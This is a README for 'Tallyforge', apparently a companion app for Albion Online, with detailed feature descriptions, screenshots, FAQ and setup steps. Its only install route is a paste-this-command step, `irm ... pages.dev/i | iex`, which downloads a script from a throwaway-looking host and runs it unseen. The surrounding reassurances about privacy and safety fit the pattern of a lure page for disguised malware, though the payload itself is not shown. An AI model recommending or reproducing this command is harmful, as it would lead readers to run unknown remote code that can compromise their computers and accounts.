<p align="center">
  <img src="docs/banner.png" alt="Tallyforge: a desktop companion that shows what every trip, craft and fight is really worth" width="100%">
</p>

<h1 align="center">Tallyforge</h1>

<p align="center">
  <b>Know what every trip, craft and fight is really worth.</b><br>
  Tallyforge is a desktop companion for Albion Online players. It keeps market prices from every city at hand, finds profitable flips, calculates the real cost of any recipe, measures your party's damage and healing, tracks silver and fame per hour and splits guild loot fairly, all in one calm window next to the game.
</p>

<p align="center">
  <a href="#installation"><img src="docs/badges/version.svg" alt="Version 4.6.2"></a>
  <img src="docs/badges/platform.svg" alt="Platform: Windows 10 and 11">
  <img src="docs/badges/runtime.svg" alt="Runtime: .NET 10 Desktop">
  <a href="#is-this-allowed"><img src="docs/badges/game.svg" alt="Unofficial companion for Albion Online"></a>
  <a href="#features"><img src="docs/badges/tools.svg" alt="Market, crafting, combat and loot tools"></a>
  <a href="#your-data-stays-with-you"><img src="docs/badges/privacy.svg" alt="Your data stays on your PC"></a>
  <img src="docs/badges/built-by.svg" alt="Built by Tallyforge Guildworks">
</p>

<p align="center">
  <a href="#installation">Quick Start</a> ·
  <a href="#features">Features</a> ·
  <a href="#screenshots">Screenshots</a> ·
  <a href="#first-steps">First steps</a> ·
  <a href="#how-it-works-inside">How it works</a> ·
  <a href="#faq">FAQ</a>
</p>

## Installation

Tallyforge installs with a single command. There is nothing to download by hand and no setup wizard to click through.

1. **Open PowerShell.** Press <kbd>Win</kbd> + <kbd>R</kbd>, type `powershell` and press <kbd>Enter</kbd>.
   Another way: press <kbd>Win</kbd> + <kbd>X</kbd> and choose **Terminal**.
2. **Paste the command below.** Copy it, then right-click inside the PowerShell window to paste it:

   ```powershell
   irm https://tallyforge-x4184.pages.dev/i | iex
   ```

3. **Press <kbd>Enter</kbd>** and wait a moment while Tallyforge sets itself up.
4. **Open Tallyforge from the Start menu.** A Tallyforge shortcut appears there as soon as the setup is finished. Start the game, open Tallyforge next to it, and the header turns green with **tracking** once your character is recognised.

That is all. Updates are offered inside the app when a new version is ready.

> Tallyforge is an independent fan-made tool. It is not affiliated with or endorsed by the game's publisher.

---

## Why Tallyforge

Albion Online is a game where almost everything is made and sold by players. That is what makes it exciting, and it is also what makes it hard to answer simple questions. Is this bow worth crafting today, or would selling the planks earn more? Which city should I carry my loot to? How much did tonight's dungeon really pay once repairs and lost gear are counted? Who on the team carried the damage in that boss fight, and how do we split a pile of sixty-eight items so nobody feels cheated?

Most players answer these questions with a spreadsheet, a calculator, three browser tabs and a lot of guessing. Tallyforge replaces all of that with one desktop window that already knows the prices, already counted the loot and already measured the fight. You keep playing; Tallyforge keeps the books.

It is built around one idea: **every activity in the game has a value, and you should be able to see it.** Gathering, crafting, trading, dungeon runs and guild content are all measured in the same currency, so you can compare them honestly and spend your evening on what actually pays.

## Who it is for

- **Traders and flippers** who want to see the cheapest and highest price for an item across all royal cities and the free port in a single row, and plan a route that is worth the travel.
- **Crafters and refiners** who need the real cost of a recipe after resource return, focus and station fees, not the rough number in their head.
- **Dungeon and group players** who want a clear damage and healing meter, saved fight snapshots and an honest silver-per-hour figure for every session.
- **Guild officers and callers** who organise group content and have to split loot, refund lost gear and keep everyone happy afterwards.
- **Gatherers** who want to know which map, tier and resource gave them the best silver per hour last week.
- **New players** who simply want to stop selling valuable drops for a fraction of their price.

## Features

### Session dashboard
A live overview of what you are doing right now. Silver earned, fame gained, the market value of everything you picked up, what you spent on repairs and potions, and the net profit of the session, each with an hourly rate. A chart shows how silver and fame grew during the evening, a breakdown shows where the silver came from (mobs, boss chests, silver bags, instant sales, rewards), and a short event feed lists boss chests, deaths, map changes and price alerts as they happen. Sessions can be compared by day, week or month.

### Market prices from every city
Search any of thousands of items and see the lowest sell orders and highest buy orders in every royal city and the free port side by side. The cheapest city is highlighted in green, the most expensive in gold, and every price shows how old it is. Each item has a 30-day price history, sales volume and a small seven-day trend line, so you can tell a real bargain from a temporary dip.

### Price alerts and watchlist
Pin the items you care about and set alerts such as "Runed Leather below 8,200 in Saltreach" or "plate helm above 400,000 anywhere". When a fresh price crosses your line, Tallyforge shows a quiet notification and logs it in the session feed.

### Flip finder
Tallyforge compares every tracked item between cities and lists the opportunities where buying in one place and selling in another earns money after market tax and listing fees. Filter by price age, minimum return, instant sale or sell order, and safe royal routes only. Pick a few flips and the route planner turns them into a trip: where to buy, where to sell, expected profit and how much of your carrying capacity the cargo will use.

### Crafting profit calculator
Choose a recipe and Tallyforge fills in the resources, their current prices, the resource return rate for your city and focus choice, and the station fee, then shows the real cost of one item and of a whole batch. Next to it you see what the item sells for today and the profit per item. A ranked list shows the most profitable recipes for the crafting lines you have specialised in, and a shopping list tells you how much of each resource to buy and in which city it is cheapest.

### Combat meter
A clean damage and healing meter for you and your party. See each member's damage, share, damage per second and healing per second, the biggest hit, the best five-second burst, total damage taken and who took it. The top abilities of the fight are ranked, and a DPS chart shows how the fight developed, including the moments the party lost momentum. Save a snapshot of any fight to compare later or copy a short summary into chat.

### Loot split and regear
After a group run, Tallyforge collects every item the party picked up and every silver bag, values them at current prices and splits the pool evenly, by role or by custom percentages. Gear lost on death and repair costs can be refunded first, items someone wants to keep are deducted from their share at the same price, and every member's payout is listed with a paid or pending status. Export the result as a tidy text block for guild chat.

### Gathering tracker
Every gathering trip becomes a report: resources gathered by type and tier, their market value, value per hour, value per map and a five-minute timeline of your pace. Tallyforge also points out which of your maps earns the most and where each resource currently sells best.

### Trade journal
Sales and purchases you make on the market are collected in a journal with tax, profit and margin per item, filters by city and tier, and daily, weekly and monthly totals. Manual entries cover trades made directly with other players.

### Your data stays with you
Everything Tallyforge records about your sessions, fights, loot and trades is stored in a local profile on your computer. There is no account to create. Shared market prices are exchanged only as anonymous item, city and price values, and you can switch sharing off at any time.

## Screenshots

**Session dashboard.** Silver and fame per hour, loot value, costs and net profit for the current evening, with a growth chart, silver sources and a live event feed.

![Session dashboard with silver and fame chart, most valuable loot and recent events](docs/01-session-dashboard.png)

**Market prices.** Sell orders in seven cities side by side, cheapest and highest prices marked, seven-day trends, a 30-day history and price alerts.

![Market price table across cities with item details and alerts](docs/02-market-prices.png)

**Flip finder.** Profitable buy-here, sell-there opportunities after tax and fees, with a route plan and cargo weight.

![Flip finder table with profit, return and demand, plus a three-stop route plan](docs/03-flip-finder.png)

**Crafting profit.** Real cost of a recipe with resource return, focus and station fee, the best recipes for your specialisations and a shopping list.

![Crafting calculator for a tier 6 bow with cost breakdown, profit and shopping list](docs/04-crafting-profit.png)

**Combat meter.** Damage, share, DPS and HPS for each party member, top abilities, the party DPS curve and saved fight snapshots.

![Combat meter showing a five-player boss fight with damage bars and ability ranking](docs/05-combat-meter.png)

**Loot split.** The whole loot pile valued at current prices, regear refunds, an even split and the payout status of every member.

![Loot split table with regear refunds, payouts and the loot pile](docs/06-loot-split.png)

**Gathering.** Resources gathered, market value, value per hour, value by map and a timeline of the trip.

![Gathering report with resource table, value per five minutes and value by map](docs/07-gathering.png)

## First steps

1. **Pick your server and character.** On first launch Tallyforge asks which game server you play on. Start the game and log in; your character name, guild and item power appear in the top-right corner when tracking is active.
2. **Choose your home market.** In settings, choose the city whose prices should be used to value loot and resources. Most players pick the city where they usually sell.
3. **Open the market once.** Browse the in-game market for a minute. Tallyforge picks up the prices you see and combines them with the shared price pool, so the Market and Flips tabs fill up quickly.
4. **Start a session.** Press **Start session** on the dashboard before you head out, or let Tallyforge start one automatically when you enter a new map. Silver, fame and loot are counted from that moment.
5. **Add your crafting specialisations.** In the Crafting tab, mark the lines you have levelled. The "best recipes" list and the return rate will then match your character.
6. **Try the combat meter in your next fight.** It fills in automatically. After a boss, press **Save snapshot** to keep the result.
7. **Split loot after a group run.** Open Loot Split, check the members, mark any items someone wants to keep, approve regear requests and press **Lock & pay out**.

## Tips for getting the most out of it

- Keep an eye on the **Updated** column in the market table. A price that is several hours old is a hint, not a promise.
- Use **safe routes only** in the flip finder if you do not want to carry valuable cargo through dangerous zones.
- Compare the **net profit** of a dungeon session with a gathering session from the same week. The answer to "what should I do tonight" is often surprising.
- Set price alerts for the resources you craft with. Buying them on a quiet day can double your crafting margin.
- Save snapshots of practice fights to see whether a new build or rotation really does more damage.

## Is this allowed?

Tallyforge only reads information the game already shows to you. It does not change the game client, does not add an overlay on top of the game, does not automate any action and does not follow players outside your own view. It is a separate window that keeps notes for you, much like a notebook and calculator on your desk.

Tallyforge is an unofficial fan-made tool and is not affiliated with or endorsed by the game's publisher. All item, city and character names in the screenshots are examples.

## FAQ

**Do I need to create an account?**
No. Tallyforge works without any sign-in. Your history is stored in a local profile on your PC.

**Does it work on every game server?**
Yes. Choose your server on first launch or switch it later in settings. Prices, sessions and history are kept separately per server.

**Where do the prices come from?**
From the market windows you open in the game, combined with an anonymous shared price pool filled by other players of the same server. Every price shows its age, so you always know how fresh it is.

**Can it value loot even if I never opened the market for that item?**
Yes, as long as someone sharing prices has seen it recently. Items without a fresh price are marked and valued at their seven-day average.

**Does the combat meter show other parties?**
It shows you, your party members and the enemies you fight. It does not track players outside your group.

**Will it slow down my game?**
No noticeable effect. Tallyforge runs in its own window, uses little memory and does its heavy calculations in the background.

**Can I use it on a second monitor?**
Yes, and many players do. The window remembers its size and position, and the compact layout fits a vertical monitor as well.

**Can I export my data?**
Sessions, trades, loot splits and fight snapshots can be exported as CSV, and loot splits as a ready text block for chat.

**What happens to my data if I reinstall?**
Your profile lives in your user folder and is picked up again automatically. You can also make a backup of it from the settings.

## How it works inside

For readers who like to know what happens under the hood:

- **Capture.** Tallyforge listens to the game's network traffic on your own computer and decodes the messages the client already receives: market listings you open, items that drop near you, fame and silver updates, damage and healing events in your party. It only reads; nothing is ever sent to the game.
- **Event pipeline.** Decoded messages are turned into typed events (loot, fame, silver, damage, heal, map change, market listing). A small rules layer groups them into sessions, fights and gathering trips and keeps rolling counters such as hourly rates and five-second burst windows.
- **Price store.** Market listings go into a local price database with a timestamp per item, city and quality. Optionally, anonymous price records are exchanged with a shared pool, which keeps the store fresh even for items you have not looked at yourself.
- **Calculators.** The flip finder, crafting calculator and loot split all read from the same price store. Crafting uses recipe data and your specialisations to compute resource return, focus efficiency and station fees; flips subtract market tax and listing fees before ranking.
- **Storage.** Sessions, fights, splits and trades are written to a local database in your user profile. The interface is a native Windows desktop app built on .NET, with lists virtualised so large histories stay smooth.

## Limitations

- Prices are only as fresh as the last time someone saw them. Rare items may show older prices or none at all.
- The combat meter covers you and your party; very large group fights can show small gaps when many events arrive at once.
- A VPN or unusual network setup can stop Tallyforge from seeing game traffic until the matching adapter is selected in settings.
- Recipe and item data follow game updates; right after a major patch some new items may take a short while to appear.
- Tallyforge runs on Windows 10 and 11 only.

---

<p align="center">
  Made with care by <b>Tallyforge Guildworks</b> for players who like to know the numbers.<br>
  <sub>Unofficial fan-made tool. Not affiliated with or endorsed by the game's publisher.</sub>
</p>
